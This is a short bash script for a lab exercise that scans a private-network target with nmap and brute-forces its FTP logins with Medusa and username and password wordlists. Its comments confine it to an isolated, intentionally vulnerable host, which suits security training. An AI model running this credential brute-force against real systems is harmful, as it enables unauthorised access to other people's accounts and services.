#!/usr/bin/env bash
#
# Scenario 1 - FTP brute force with Medusa
# Lab only: isolated host-only network, intentionally vulnerable target.
#
set -euo pipefail

TARGET="192.168.56.101"
USERS="usuarios.txt"
PASSWORDS="senhas-pequena.txt"

# 1. Connectivity check
ping -c 4 "$TARGET"

# 2. Recon: ports and service versions (-n avoids the Nmap 7.991 DNS bug)
nmap -n -sV -p 21,22,80,139,445 "$TARGET"

# 3. Brute-force the FTP service (-f stops at the first valid login)
medusa -h "$TARGET" -U "$USERS" -P "$PASSWORDS" -M ftp -t 6 -f

# 4. Validate the access manually with the credentials found:
#    ftp "$TARGET"
